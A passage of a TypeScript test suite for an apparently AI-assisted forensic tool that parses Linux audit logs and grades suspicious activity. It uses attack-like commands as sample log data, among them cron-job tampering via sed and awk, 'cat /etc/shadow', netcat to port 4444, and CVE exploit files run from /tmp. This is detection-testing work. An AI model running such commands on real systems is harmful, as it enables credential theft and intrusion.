    ["/usr/bin/sed", String.raw`sed -i $'1i\\n/etc/cron.hourly/0anacron:\\n' /etc/cron.hourly/job`],
    ["/usr/bin/gawk", String.raw`awk -v progname=/etc/cron.hourly/0anacron "BEGIN { system(\"id\") }"`],
  ])("still raises a quoted command that is not housekeeping: %s %s", (exe, cmdline) => {
    const e = one(auoms(exe, cmdline));
    expect(e.severity).toBe("Medium");
    expect(e.mitreTechniques).toContain("T1053.003");
  });

  it("raises and shows the whole of a command with a quote before a name=value word", () => {
    const cmdline = String.raw`sed $'1i\' /etc/cron.hourly/0anacron:\" k=v\n1e id'`;
    const e = one(auoms("/usr/bin/sed", cmdline));
    expect(e.description).toContain(cmdline);
    expect(e.severity).toBe("Medium");
    expect(e.mitreTechniques).toContain("T1053.003");
  });

  it("counts quoted log lines of two housekeeping runs in one row", () => {
    const runs = ["4410", "5521"].map((pid) => auoms("/usr/bin/logger", quotedLogger(pid)));
    const { events } = parseAuditdLog(runs.join("\n"));
    expect(events).toHaveLength(1);
    expect(events[0]).toMatchObject({ severity: "Low", count: 2 });
  });

  const avc = (status: string, operation: string): string =>
    `type=AVC msg=audit(1764928800.123:${n++}): apparmor="${status}" operation="${operation}" profile="unconfined" name="docker-default" pid=77 comm="apparmor_parser"`;

  it("does not call a loaded AppArmor profile a denial", () => {
    for (const operation of ["profile_load", "profile_replace"]) {
      const e = one(avc("STATUS", operation));
      expect(e.severity).toBe("Low");
      expect(e.description).toContain("AppArmor profile loaded");
      expect(e.mitreTechniques).toEqual([]);
    }
    for (const line of [avc("STATUS", "profile_remove"), avc("DENIED", "open")]) {
      expect(one(line).severity).toBe("Medium");
      expect(one(line).description).toContain("access denial");
    }
  });

  const promiscuous = (dev: string, exe: string): string => {
    const stamp = `audit(1764928800.123:${n++})`;
    return [
      `type=ANOM_PROMISCUOUS msg=${stamp}: ${dev ? `dev=${dev} ` : ""}prom=256 old_prom=0 auid=0 uid=0 gid=0 ses=1`,
      `type=SYSCALL msg=${stamp}: syscall=44 success=yes pid=10 uid=0 comm="x" exe="${exe}"`,
    ].join("\n");
  };

  it("grades a container's own network interface Low and a capture High", () => {
    for (const exe of ["/opt/cni/bin/bridge", "/usr/bin/dockerd"])
      expect(one(promiscuous("veth1a2b", exe)).severity).toBe("Low");
    for (const [dev, exe] of [
      ["veth1a2b", "/usr/bin/tcpdump"],
      ["eth0", "/usr/bin/dockerd"],
      ["", "/usr/bin/dockerd"],
      ["veth1a2b", "/tmp/dockerd"],
    ])
      expect(one(promiscuous(dev, exe)).severity).toBe("High");
  });
});

describe("parseAuditdLog — a failed and a successful record stay two rows (#4177)", () => {
  const T0 = Date.UTC(2026, 2, 1, 10, 0, 0) / 1000;
  const at = (seconds: number): string => new Date((T0 + seconds) * 1000).toISOString();
  let serial = 5000;
  const head = (type: string, seconds: number): string =>
    `node=web01 type=${type} msg=audit(${T0 + seconds}.000:${serial++}):`;
  const sudo = (seconds: number, res: string, cmd = "systemctl restart nginx"): string =>
    `${head("USER_CMD", seconds)} pid=70 uid=1001 auid=1001 ses=4 msg='cwd="/srv" ` +
    `cmd=${Buffer.from(cmd).toString("hex").toUpperCase()} exe="/usr/bin/sudo" terminal=pts/0 res=${res}'`;
  const ssh = (seconds: number, res: string): string =>
    `${head("USER_AUTH", seconds)} pid=80 uid=0 auid=4294967295 ses=4294967295 msg='op=password ` +
    `acct="dana" exe="/usr/sbin/sshd" hostname=203.0.113.9 addr=203.0.113.9 terminal=ssh res=${res}'`;
  const rows = (...lines: string[]) =>
    [...parseAuditdLog(lines.join("\n")).events].sort((a, b) => a.timestamp.localeCompare(b.timestamp));

  it.each([
    ["failed", "success"],
    ["success", "failed"],
  ])("gives one sudo command that %s and then %s two rows", (first, second) => {
    const events = rows(sudo(0, first), sudo(20, second));
    expect(events.map((e) => e.timestamp)).toEqual([at(0), at(20)]);
    expect(events.map((e) => e.description.includes("res=failed"))).toEqual([
      first === "failed",
      second === "failed",
    ]);
    // A command that is not a sign-in has a stored outcome only when it failed (#4150).
    expect(events.map((e) => e.canonical?.event.outcome === "failed")).toEqual([
      first === "failed",
      second === "failed",
    ]);
    expect(events.map((e) => e.count ?? 1)).toEqual([1, 1]);
  });

  it.each(["success", "failed"])("still counts two sudo commands with the result %s on one row", (res) => {
    const events = rows(sudo(0, res), sudo(20, res));
    expect(events).toHaveLength(1);
    expect(events[0]).toMatchObject({ count: 2, timestamp: at(0), endTimestamp: at(20) });
  });

  it("shows the sign-in that worked after six refused ones", () => {
    const events = rows(...[0, 5, 10, 15, 20, 25].map((s) => ssh(s, "failed")), ssh(30, "success"));
    expect(events).toHaveLength(2);
    expect(events[0]).toMatchObject({ severity: "Medium", count: 6, timestamp: at(0), endTimestamp: at(25) });
    expect(events[1]).toMatchObject({ severity: "Low", timestamp: at(30), srcIp: "203.0.113.9" });
    expect(events[1].description).not.toContain("res=failed");
    const logons = events.map((e) => parseLoginEvent({ ...e, relatedFindingIds: [], sourceScreenshots: [] }));
    expect(logons.map((l) => [l?.account, l?.host, l?.outcome])).toEqual([
      ["dana", "web01", "failed"],
      ["dana", "web01", "success"],
    ]);
  });

  it("keeps the two results of a very long command apart", () => {
    const long = `tar -cf /srv/backup.tar ${"x".repeat(500)}`;
    expect(rows(sudo(0, "failed", long), sudo(20, "success", long))).toHaveLength(2);
  });

  it("gives a watched file that was refused and then read two rows", () => {
    const open = (seconds: number, success: string): string =>
      `${head("SYSCALL", seconds)} arch=c000003e syscall=257 success=${success} exit=${success === "no" ? -13 : 3} ` +
      `pid=90 auid=1001 uid=1001 comm="cat" exe="/usr/bin/cat" key="payroll"`;
    const events = rows(open(0, "no"), open(20, "yes"));
    expect(events.map((e) => [e.timestamp, e.description.includes("res=failed")])).toEqual([
      [at(0), true],
      [at(20), false],
    ]);
  });

  // The kernel writes its own records with a number, and `ausearch -i` prints that number as a word.
  it.each([
    ["0", "1"],
    ["no", "yes"],
  ])("reads the kernel's res=%s as a failure and res=%s as none", (bad, good) => {
    const rule = (seconds: number, res: string): string =>
      `${head("CONFIG_CHANGE", seconds)} auid=1001 ses=4 op=remove_rule key="payroll" list=4 res=${res}`;
    const events = rows(rule(0, bad), rule(20, good));
    expect(events.map((e) => [e.timestamp, e.description.includes("res=failed")])).toEqual([
      [at(0), true],
      [at(20), false],
    ]);
    expect(events[0].canonical?.event.outcome).toBe("failed");
    expect(events[1].canonical?.event.outcome).toBeUndefined();
    expect(events[0].severity).toBe(events[1].severity);
  });
});

describe("parseAuditdLog — a number that names a target keeps rows apart (#4183)", () => {
  let serial = 7000;
  const T0 = 1764928800;
  const exec = (command: string, { uid = 0, exe = "/usr/bin/tool" } = {}): string => {
    const stamp = `audit(${T0 + serial}.000:${serial++})`;
    return (
      `node=db01 type=SYSCALL msg=${stamp}: syscall=59 success=yes pid=10 uid=${uid} comm="x" exe="${exe}"\n` +
      `node=db01 type=EXECVE msg=${stamp}: argc=1 a0=${Buffer.from(`${command} `).toString("hex")}`
    );
  };
  const events = (...lines: string[]) => parseAuditdLog(lines.join("\n")).events;
  const pair = (a: string, b: string) => events(exec(a), exec(b));

  it.each([
    ["ping -c 1 192.0.2.105", "ping -c 1 192.0.2.205"],
    ["curl http://198.51.100.7:8080/x", "curl http://198.51.100.7:9090/x"],
    ["ssh -p 2222 dana@192.0.2.5", "ssh -p 2022 dana@192.0.2.5"],
    ["nc 192.0.2.5 4444", "nc 192.0.2.5 5555"],
    ["nmap -p 8080 192.0.2.5", "nmap -p 8443 192.0.2.5"],
    ["chmod 4755 /srv/x", "chmod 0755 /srv/x"],
    ["ls /tmp/CVE-2021-4034", "ls /tmp/CVE-2021-3156"],
    ["ls /tmp/CVE-2021-44228", "ls /tmp/CVE-2021-41773"],
    // An exploit saved under its catalogue number.
    ["python3 /tmp/50383.py", "python3 /tmp/50808.py"],
    ["scp /srv/a /tmp/out-192.0.2.105", "scp /srv/a /tmp/out-192.0.2.205"],
    // `-P` and `-i` of lsof are not a process id.
    ["lsof -nP -i :8080", "lsof -nP -i :9090"],
    // The port of a program that strace, nsenter or gdb starts.
    ["strace -f ssh -p 2222 dana@192.0.2.5", "strace -f ssh -p 2022 dana@192.0.2.5"],
    ["nsenter -t 4410 -n nmap -p 8080 192.0.2.5", "nsenter -t 4410 -n nmap -p 8443 192.0.2.5"],
    ["gdb --args ssh -p 2222 192.0.2.5", "gdb --args ssh -p 2022 192.0.2.5"],
    // The next line of a script: its line breaks are spaces by now.
    ["sh -c ps aux\nssh -p 2222 192.0.2.5", "sh -c ps aux\nssh -p 2022 192.0.2.5"],
    ["sh -c lsof -i\nssh -p 2222 192.0.2.5", "sh -c lsof -i\nssh -p 2022 192.0.2.5"],
    // An address written as one number.
    ["curl http://1760622629/x", "curl http://1760622630/x"],
  ])("gives two rows: %s | %s", (a, b) => {
    const rows = pair(a, b);
    expect(rows).toHaveLength(2);
    for (const [i, command] of [a, b].entries()) {
      expect(rows[i].description).toContain(`cmd=${command.replace("\n", " ")}`);
      expect(rows[i].count ?? 1).toBe(1);
    }
  });

  it("gives one command by two accounts two rows", () => {
    const rows = events(exec("cat /etc/shadow", { uid: 1001 }), exec("cat /etc/shadow", { uid: 1002 }));
    expect(rows.map((e) => /acct=(\d+)/.exec(e.description)?.[1])).toEqual(["1001", "1002"]);
  });

  it("gives two programs that differ in a number two rows", () => {
    const rows = events(exec("run", { exe: "/srv/agent-101" }), exec("run", { exe: "/srv/agent-102" }));
    expect(rows.map((e) => e.processName)).toEqual(["agent-101", "agent-102"]);
  });

  it.each([
    ["kill -9 4410", "kill -9 5521"],
    ["/bin/kill -s TERM 4410 4411", "/bin/kill -s TERM 5521 5522"],
    ["cat /proc/4410/status", "cat /proc/5521/status"],
    ["ps -p 4410 -o comm=", "ps -p 5521 -o comm="],
    ["ps -o pid= --ppid 4410", "ps -o pid= --ppid 5521"],
    ["ps -fp 4410,4411", "ps -fp 5521,5522"],
    ["sh -c ps -p 4410; echo", "sh -c ps -p 5521; echo"],
    ["sh -c echo $(ps -eo comm= -p 4410)", "sh -c echo $(ps -eo comm= -p 5521)"],
    ["lsof -nP -p 4410", "lsof -nP -p 5521"],
    ["strace -f -e trace=network -s 1000 -p 4410", "strace -f -e trace=network -s 1000 -p 5521"],
    ["gdb -batch -ex bt -p 4410", "gdb -batch -ex bt -p 5521"],
    ["nsenter -m -t 4410 -n ip addr", "nsenter -m -t 5521 -n ip addr"],
    ["nsenter --target 4410 --mount sh", "nsenter --target 5521 --mount sh"],
    ["tail --pid=4410 -f /srv/log", "tail --pid=5521 -f /srv/log"],
    ["logger -t run-parts[4410] done", "logger -t run-parts[5521] done"],
    ["rm /tmp/job.4410", "rm /tmp/job.5521"],
    ["rm /tmp/job-44101.log", "rm /tmp/job-55212.log"],
    [
      "rm -rf /root/.ansible/tmp/ansible-tmp-1764928800.1234-4410-112233445566/",
      "rm -rf /root/.ansible/tmp/ansible-tmp-1764929900.5678-5521-665544332211/",
    ],
    ["date -d @1764928800", "date -d @1764929900"],
    ["report --since 1764928800123", "report --since 1764929900456"],
  ])("still counts one repeated command on one row: %s | %s", (a, b) => {
    const rows = pair(a, b);
    expect(rows).toHaveLength(1);
    expect(rows[0].count).toBe(2);
  });

  describe("aureport", () => {
    const rows = (...columns: string[]) =>
      events(...columns.map((c, i) => `${i + 1}. 04/13/2024 10:00:0${i} ${c}`));

    it("gives two addresses and two accounts their own rows", () => {
      const from = (acct: string, ip: string, event: number): string =>
        `${acct} ${ip} ssh /usr/sbin/sshd no ${event}`;
      expect(rows(from("dana", "203.0.113.10", 234), from("dana", "203.0.113.45", 235))).toHaveLength(2);
      expect(rows(from("1001", "203.0.113.10", 234), from("1002", "203.0.113.10", 235))).toHaveLength(2);
      const same = rows(from("dana", "203.0.113.10", 234), from("dana", "203.0.113.10", 235));
      expect(same).toHaveLength(1);
      expect(same[0].count).toBe(2);
    });

    it("ignores the event number where the event report puts it: first", () => {
      expect(rows("234 USER_LOGIN 1001 yes", "235 USER_LOGIN 1001 yes")).toHaveLength(1);
      expect(rows("234 USER_LOGIN 1001 yes", "235 USER_LOGIN 1002 yes")).toHaveLength(2);
    });

    it("keeps two very long rows apart", () => {
      const long = `/srv/${"x".repeat(500)}`;
      expect(
        rows(`${long}a open yes /usr/bin/cat 1001 9`, `${long}b open yes /usr/bin/cat 1001 9`),
      ).toHaveLength(2);
    });
  });
});

describe("foldRunNumbers (#4183)", () => {
  // A number today's older rule kept is never ignored now, so no two rows that were apart join.
  it.each(["kill 41", "cat /proc/41/status", "lsof -p4410", "kill 192.0.2.5", "pkill 4410"])(
    "leaves %s as it is",
    (command) => expect(foldRunNumbers(command)).toBe(command),
  );

  const SIZE = 200_000;
  const fill = (unit: string): string => unit.repeat(Math.ceil(SIZE / unit.length));
  it.each([
    ["digits", "1".repeat(SIZE)],
    ["spaces after kill", `kill${" ".repeat(SIZE)}x`],
    ["kill arguments", `kill${fill(" -9")}.`],
    ["one long kill argument", `kill -${"a".repeat(SIZE)}.`],
    ["kill repeated", fill("kill ")],
    ["temp digits", `/tmp/${"1".repeat(SIZE)}x`],
    ["temp dotted parts", `/tmp/${fill("a.111")}x`],
    ["temp folders", fill("/tmp/")],
    ["ps option letters", `ps -${"p".repeat(SIZE)}`],
    ["ps options", `ps${fill(" -p 111,")}`],
    ["gdb options", `gdb${fill(" -ex -p 111,")}`],
    ["strace options", `strace${fill(" -e -s 1000")} x`],
    ["strace repeated", fill("strace -s ")],
    ["nsenter spaces", `nsenter -t${" ".repeat(SIZE)}x`],
    ["ansible folder", `ansible-tmp-${fill("1.-")}`],
    ["brackets", fill("a[111")],
  ])("stays fast on a 200,000-character command: %s", (_name, command) => {
    const start = performance.now();
    foldRunNumbers(command);
    expect(performance.now() - start).toBeLessThan(300);
  });
});

describe("parseAuditdLog — records from different addresses stay separate rows (#4190)", () => {
  const T0 = Date.UTC(2026, 2, 1, 10, 0, 0) / 1000;
  const at = (seconds: number): string => new Date((T0 + seconds) * 1000).toISOString();
  const [ONE, TWO] = ["203.0.113.10", "198.51.100.20"];
  let serial = 8000;
  const ssh = (seconds: number, addr: string, res = "failed", type = "USER_AUTH"): string =>
    `node=web01 type=${type} msg=audit(${T0 + seconds}.000:${serial++}): pid=80 uid=0 auid=4294967295 ` +
    `msg='op=password acct="dana" exe="/usr/sbin/sshd" hostname=${addr} addr=${addr} terminal=ssh res=${res}'`;
  const rows = (...lines: string[]) =>
    parseAuditdLog(lines.join("\n"))
      .events.sort((a, b) => a.timestamp.localeCompare(b.timestamp))
      .map((e, i) => ({ ...e, id: `e${i}`, relatedFindingIds: [], sourceScreenshots: [] }));

  it.each(["USER_AUTH", "USER_LOGIN", "USER_ERR", "ANOM_LOGIN_FAILURES", "USER_START"])(
    "gives %s from two addresses two rows, each with its own count, times and address",
    (type) => {
      const events = rows(
        ssh(0, ONE, "failed", type),
        ssh(5, TWO, "failed", type),
        ssh(10, ONE, "failed", type),
      );
      expect(events.map((e) => [e.srcIp, e.count ?? 1, e.timestamp, e.endTimestamp])).toEqual([
        [ONE, 2, at(0), at(10)],
        [TWO, 1, at(5), undefined],
      ]);
      expect(events[0].description).toContain(`addr=${ONE}`);
      expect(events[1].description).toContain(`addr=${TWO}`);
    },
  );

  it("shows a good sign-in from an unknown address beside the owner's usual one", () => {
    const events = rows(ssh(0, "192.0.2.5", "success", "USER_LOGIN"), ssh(60, TWO, "success", "USER_LOGIN"));
    expect(events.map((e) => parseLoginEvent(e)?.sourceIp)).toEqual(["192.0.2.5", TWO]);
  });

  it("still counts one address on one row, also in its IPv6-mapped form", () => {
    expect(rows(ssh(0, ONE), ssh(5, ONE), ssh(10, `::ffff:${ONE}`))).toMatchObject([
      { count: 3, srcIp: ONE },
    ]);
  });

  it("still counts records that name no address on one row", () => {
    expect(rows(ssh(0, "?"), ssh(5, "?"))).toMatchObject([{ count: 2 }]);
  });

  it("tells the AI how many addresses a burst of rows holds", () => {
    const events = rows(...[1, 2, 3, 4, 5].map((n) => ssh(n, `203.0.113.${n}`)));
    expect(events).toHaveLength(5);
    const [group] = groupDetections(events);
    expect(renderGroupSuffix(group)).toContain("from 5 addresses (203.0.113.1,");
  });

  it("raises a counted row for an attacker address its text does not show", () => {
    const [event, ...others] = rows(...Array.from({ length: 60 }, (_, n) => ssh(n, `203.0.113.${n + 1}`)));
    expect(others).toEqual([]);
    expect(event.count).toBe(60);
    expect(event.description).toContain("from 60 different addresses (203.0.113.1,");
    expect(event.description).not.toContain("203.0.113.44");
    expect(parseLoginEvent(event)?.sourceIp).toBeUndefined();
    expect(withAttackerRaise(event, new Set(["203.0.113.44"])).severity).toBe("High");
  });

  it("keeps every record on its own row, with its address, when rows are not counted", () => {
    const text = Array.from({ length: 11 }, (_, n) => ssh(n, `203.0.113.${n + 1}`)).join("\n");
    const { events } = parseAuditdLog(text, { aggregate: false });
    expect(events).toHaveLength(11);
    for (const e of events) expect(e.srcIp).toMatch(/^203\.0\.113\./);
  });

  it("stores the caller's address for the attacker label, and never a connection's destination", () => {
    const [signIn] = rows(ssh(0, ONE));
    expect(signIn.canonical?.labelAddresses).toEqual([{ address: ONE, role: "source" }]);
    expect(canonicalConformanceIssues(signIn.canonical)).toEqual([]);
    const [connection] = rows(
      `node=web01 type=SOCKADDR msg=audit(${T0}.000:1): saddr=0200115CC0000207000000000000000000`,
    );
    expect(connection.srcIp).toBe("192.0.2.7");
    expect(connection.canonical?.labelAddresses).toBeUndefined();
  });
});

describe("parseAuditdLog — failed sign-ins of an aureport table (#4194)", () => {
  const table = (...columns: string[]): string =>
    columns.map((c, i) => `${i + 1}. 03/13/2026 10:00:${String(i % 60).padStart(2, "0")} ${c}`).join("\n");
  const rows = (...columns: string[]) => parseAuditdLog(table(...columns)).events;
  const refused = (address: string, event: number, acct = "dana"): string =>
    `${acct} ${address} ssh /usr/sbin/sshd no ${event}`;
  const callers = (n: number, acct?: string): string[] =>
    Array.from({ length: n }, (_, i) =>
      refused(`198.18.${Math.floor(i / 250)}.${(i % 250) + 1}`, 1000 + i, acct),
    );

  it.each([
    "dana 203.0.113.10 ssh /usr/sbin/sshd no 234",
    "dana 203.0.113.10 ssh /usr/sbin/sshd no",
    "dana gw.example.com ssh ? no 234",
    "dana ? pts/0 /usr/bin/sudo no 234",
    "1001 203.0.113.10 /dev/pts/1 /usr/sbin/sshd no 234",
    "234 USER_LOGIN 1001 no",
    "234 USER_AUTH dana no",
    // An account that does not exist: OpenSSH writes a phrase in its place (#4215).
    "(invalid user) 203.0.113.10 ssh /usr/sbin/sshd no 234",
    "(invalid user) ? ssh /usr/sbin/sshd no 234",
    "(unknown user) 203.0.113.10 ssh /usr/sbin/sshd no",
    "(unknown user) ? ssh /usr/sbin/sshd no 234",
  ])("grades %j like any refused sign-in", (columns) => {
    const [event] = rows(columns);
    expect(event).toMatchObject({ severity: "Medium", mitreTechniques: ["T1110"] });
    expect(event.description).toBe(`aureport: ${columns} | res=failed`);
  });

  it.each([
    "dana 203.0.113.10 ssh /usr/sbin/sshd yes 234",
    "(invalid user) 203.0.113.10 ssh /usr/sbin/sshd yes 234",
    "1001 ? pts/0 /usr/sbin/useradd newacct no 234", // a failed account change has one column more
    "1001 ? pts/0 /usr/sbin/useradd ? no 234", // the same with no account name
    "1001 ? ? ? ? no 234",
    "CONFIG_CHANGE 1001 no 234",
    "payroll no /usr/bin/cat 1001 234", // use of an audit key
    "/srv/payroll.csv openat no /usr/bin/cat 1001 234", // access to a file
  ])("leaves %j as it is", (columns) => {
    const [event] = rows(columns);
    expect(event).toMatchObject({ severity: "Info", mitreTechniques: [] });
    expect(event.description).toBe(`aureport: ${columns}`);
  });

  it("gives ten callers ten rows and eleven one row that counts them", () => {
    expect(rows(...callers(10))).toHaveLength(10);
    const [event, ...others] = rows(...callers(11));
    expect(others).toEqual([]);
    expect(event.count).toBe(11);
    expect(event.description).toBe(
      "aureport: dana from 11 different addresses (198.18.0.1, 198.18.0.2, 198.18.0.3, 198.18.0.4, 198.18.0.5," +
        " +6 more) ssh /usr/sbin/sshd no 1000 | res=failed",
    );
  });

  it("keeps the callers of an account that does not exist apart, and counts more than ten (#4215)", () => {
    const acct = "(invalid user)";
    const two = rows(refused("203.0.113.10", 234, acct), refused("198.51.100.20", 235, acct));
    expect(two.map((e) => e.canonical?.labelAddresses ?? e.labelAddresses)).toEqual([
      [{ address: "203.0.113.10", role: "source" }],
      [{ address: "198.51.100.20", role: "source" }],
    ]);
    const [event, ...others] = rows(...callers(11, acct));
    expect(others).toEqual([]);
    expect(event.count).toBe(11);
    expect(event.description).toBe(
      "aureport: (invalid user) from 11 different addresses (198.18.0.1, 198.18.0.2, 198.18.0.3, 198.18.0.4," +
        " 198.18.0.5, +6 more) ssh /usr/sbin/sshd no 1000 | res=failed",
    );
  });

  it.each([
    "234 SYSCALL dana no",
    "234 CRED_ACQ dana no",
    "234 USER_CMD dana no",
    "/opt/failed/agent pts/0 ? 1001 234", // a program in a folder with that name
  ])("does not call %j password guessing (#4215)", (columns) => {
    expect(rows(columns)[0]).toMatchObject({ severity: "Low", mitreTechniques: [] });
  });

  it.each(["234 USER_ERR dana no", "234 ANOM_LOGIN_FAILURES dana no"])(
    "keeps the technique of %j (#4215)",
    (columns) => {
      expect(rows(columns)[0]).toMatchObject({ severity: "Low", mitreTechniques: ["T1110"] });
    },
  );

  it("keeps an account name that looks like an address", () => {
    const [event] = rows(...callers(11, "198.18.0.1"));
    expect(event.description).toContain("aureport: 198.18.0.1 from 11 different addresses (");
  });

  it.each(["dana", "(invalid user)"])("keeps a good sign-in beside 3,000 refused ones for %s", (acct) => {
    const events = rows(...callers(3000, acct), "erin 198.51.100.20 ssh /usr/sbin/sshd yes 9000");
    expect(events).toHaveLength(2);
    expect(events[0].description).toContain("from 3000 different addresses");
    expect(events[1].description).toContain("erin 198.51.100.20");
  });

  it("stores the counted addresses with the case, not only in the parsed rows", async () => {
    const root = await mkdtemp(join(tmpdir(), "dfir-aureport-"));
    try {
      const caseStore = new CaseStore(root);
      await caseStore.createCase({ caseId: "c1", name: "n", investigator: "i", aiProvider: "mock" });
      const pipeline = new AnalysisPipeline({
        provider: new MockProvider("mock", "{}"),
        stateStore: new StateStore(caseStore),
        imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
      });
      const state = await pipeline.importAuditd("c1", table(...callers(11)), {
        label: "aureport.txt",
        idPrefix: "ad1",
        importedAt: "2026-03-02T00:00:00.000Z",
      });
      expect(state.forensicTimeline).toHaveLength(1);
      expect(state.forensicTimeline[0].canonical?.labelAddresses).toHaveLength(11);
      expect(state.forensicTimeline[0].severity).toBe("Medium");
    } finally {
      await rm(root, { recursive: true, force: true });
    }
  });

  it("says in the import note how the times of the readable form were read (#4237)", async () => {
    const root = await mkdtemp(join(tmpdir(), "dfir-ausearch-"));
    try {
      const caseStore = new CaseStore(root);
      await caseStore.createCase({ caseId: "c1", name: "n", investigator: "i", aiProvider: "mock" });
      const pipeline = new AnalysisPipeline({
        provider: new MockProvider("mock", "{}"),
        stateStore: new StateStore(caseStore),
        imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
      });
      const on = (date: string) =>
        `type=USER_LOGIN msg=audit(${date} 08:15:30.250:7001) : pid=9 uid=root msg='op=login acct=dana exe=/usr/sbin/sshd hostname=? addr=203.0.113.9 terminal=ssh res=failed' `;
      const noteOf = async (id: string, text: string) => {
        const state = await pipeline.importAuditd("c1", text, {
          label: `${id}.txt`,
          idPrefix: id,
          importedAt: "2026-04-01T00:00:00.000Z",
        });
        return state.timeline.at(-1)?.description ?? "";
      };
      const LOCAL = "record times are the local clock of the computer that printed the export, read as UTC";
      const clear = await noteOf("ad1", on("03/21/26"));
      expect(clear).toContain(LOCAL);
      expect(clear).not.toContain("have no time");
      const unclear = await noteOf("ad2", on("05/03/26"));
      expect(unclear).toContain("1 record(s) have no time");
      expect(unclear).toContain("`ausearch --raw`");
      expect(unclear).not.toContain(LOCAL);
      const raw = await noteOf("ad3", on("X").replace("X 08:15:30.250", "1774080931.250"));
      expect(raw).not.toMatch(/local clock|have no time/);
      // A report table prints the same local dates (#4255).
      const report = (date: string) => `1. ${date} 10:00:00 dana 198.51.100.7 ssh /usr/sbin/sshd yes 1`;
      const dated = await noteOf("ad4", report("25/12/26"));
      expect(dated).toContain(LOCAL);
      expect(dated).not.toContain("have no time");
      const undated = await noteOf("ad5", report("03/04/2026"));
      expect(undated).toContain("1 record(s) have no time");
      expect(undated).not.toContain(LOCAL);
    } finally {
      await rm(root, { recursive: true, force: true });
    }
  });

  it("tells the AI and the attacker label which addresses the rows hold", () => {
    const stored = (columns: string[]) =>
      rows(...columns).map((e, i) => ({
        ...stampLabelAddresses({ ...e, id: `e${i}` }),
        relatedFindingIds: [],
        sourceScreenshots: [],
      }));
    const five = stored(callers(5));
    expect(renderGroupSuffix(groupDetections(five)[0])).toContain("from 5 addresses (198.18.0.1,");
    expect(parseLoginEvent(five[0])).toBeNull();
    const [counted] = stored(callers(60));
    expect(withAttackerRaise(counted, new Set(["198.18.0.44"])).severity).toBe("High");
  });
});

describe("parseAuditdLog — connections to different addresses stay separate rows (#4194)", () => {
  const T0 = Date.UTC(2026, 2, 1, 10, 0, 0) / 1000;
  const saddr = (address: string, port = 443): string =>
    `0200${[port >> 8, port & 255, ...address.split(".").map(Number)]
      .map((b) => b.toString(16).padStart(2, "0"))
      .join("")}0000000000000000`.toUpperCase();
  interface Connect {
    address: string;
    port?: number;
    title?: string;
    exe?: string;
  }
  const connect = ({ address, port, title, exe = "/opt/agent" }: Connect, n: number): string =>
    [
      `node=web01 type=SYSCALL msg=audit(${T0 + n}.000:${n + 1}): arch=c000003e syscall=42 success=yes ` +
        `pid=80 uid=1001 comm="agent" exe="${exe}" key="net"`,
      `node=web01 type=SOCKADDR msg=audit(${T0 + n}.000:${n + 1}): saddr=${saddr(address, port)}`,
      ...(title ? [`node=web01 type=PROCTITLE msg=audit(${T0 + n}.000:${n + 1}): proctitle="${title}"`] : []),
    ].join("\n");
  const rows = (connections: readonly Connect[], ...more: string[]) =>
    parseAuditdLog([...connections.map(connect), ...more].join("\n")).events;
  const [ONE, TWO] = ["203.0.113.10", "198.51.100.20"];
  const scan = (n: number): Connect[] =>
    Array.from({ length: n }, (_, i) => ({ address: `198.18.${Math.floor(i / 250)}.${(i % 250) + 1}` }));

  it.each([undefined, "agent"])("gives two addresses two rows (command text: %s)", (title) => {
    const events = rows([
      { address: ONE, title },
      { address: TWO, title },
      { address: ONE, title, port: 8443 },
    ]);
    expect(events.map((e) => [e.dstIp, e.count ?? 1])).toEqual([
      [ONE, 2],
      [TWO, 1],
    ]);
    for (const e of events) expect(e.canonical?.labelAddresses).toBeUndefined();
  });

  it("counts connections to more than ten addresses on one row that names no single one", () => {
    expect(rows(scan(10))).toHaveLength(10);
    const [event, ...others] = rows(scan(11));
    expect(others).toEqual([]);
    expect(event.count).toBe(11);
    expect(event.description).toBe(
      "auditd syscall (SYSCALL) — acct=1001 | exe=/opt/agent" +
        " | 11 different addresses (198.18.0.1, 198.18.0.2, 198.18.0.3, 198.18.0.4, 198.18.0.5, +6 more)" +
        " key=net @ web01",
    );
    expect([event.srcIp, event.dstIp, event.port]).toEqual([undefined, undefined, undefined]);
    expect(event.canonical?.network).toBeUndefined();
    expect(event.canonical?.labelAddresses?.[0]).toEqual({ address: "198.18.0.1", role: "destination" });
    expect(canonicalConformanceIssues(event.canonical)).toEqual([]);
  });

  it.each([ONE, "10.0.0.8", "127.0.0.1"])(
    "stores %s as where an outgoing connection went (#4215)",
    (address) => {
      const [event] = rows([{ address, port: 8443 }]);
      expect([event.srcIp, event.dstIp, event.port]).toEqual([undefined, address, 8443]);
      expect(event.canonical?.network).toEqual({ destination: { address, port: 8443 } });
      expect(event.canonical?.fieldProvenance["network.destination.address"]).toMatchObject({
        rawFields: ["SOCKADDR.saddr"],
      });
      expect(canonicalConformanceIssues(event.canonical)).toEqual([]);
    },
  );

  it("keeps the caller of an accepted connection as the source (#4215)", () => {
    const [event] = parseAuditdLog(connect({ address: ONE }, 0).replace("syscall=42", "syscall=43")).events;
    expect([event.srcIp, event.dstIp, event.port]).toEqual([ONE, undefined, 443]);
    expect(event.canonical?.network?.source?.address).toBe(ONE);
  });

  it("shows the direction to the AI and draws the connection in the evidence graph (#4215)", () => {
    const [event] = rows([{ address: ONE }]);
    const stored = { ...event, id: "e1", relatedFindingIds: [], sourceScreenshots: [] };
    expect(renderStructuredTags(stored)).toContain(`<net:?→${ONE}:443>`);
    const graph = buildEvidenceGraph({ ...emptyState("c1"), forensicTimeline: [stored] });
    const flow = graph.edges.find((e) => e.type === "network_flow");
    const label = (id?: string) => graph.nodes.find((n) => n.id === id)?.label;
    expect([label(flow?.source), label(flow?.target)]).toEqual(["web01", `${ONE}:443`]);
  });

  it("keeps a sudo command beside a scan of 3,000 addresses", () => {
    const sudo =
      `node=web01 type=USER_CMD msg=audit(${T0 + 9000}.000:9000): pid=80 uid=1001 ` +
      `msg='cwd="/" cmd="id" exe="/usr/bin/sudo" terminal=pts/0 res=success'`;
    const events = rows(scan(3000), sudo);
    expect(events).toHaveLength(2);
    expect(events.find((e) => e.description.includes("USER_CMD"))).toBeDefined();
    expect(events.find((e) => e.description.includes("| 3000 different addresses ("))?.count).toBe(3000);
  });
});

describe("parseAuditdLog — encoded names, enriched records and the direction of a socket call (#4231)", () => {
  const T0 = Date.UTC(2026, 2, 1, 10, 0, 0) / 1000;
  const GS = "\u001d"; // what the audit daemon writes between a record and its readable copies
  const encoded = (text: string): string => Buffer.from(text).toString("hex").toUpperCase();
  const REMOTE = "203.0.113.10";
  const bytes = (...values: number[]): string => Buffer.from(values).toString("hex").toUpperCase();
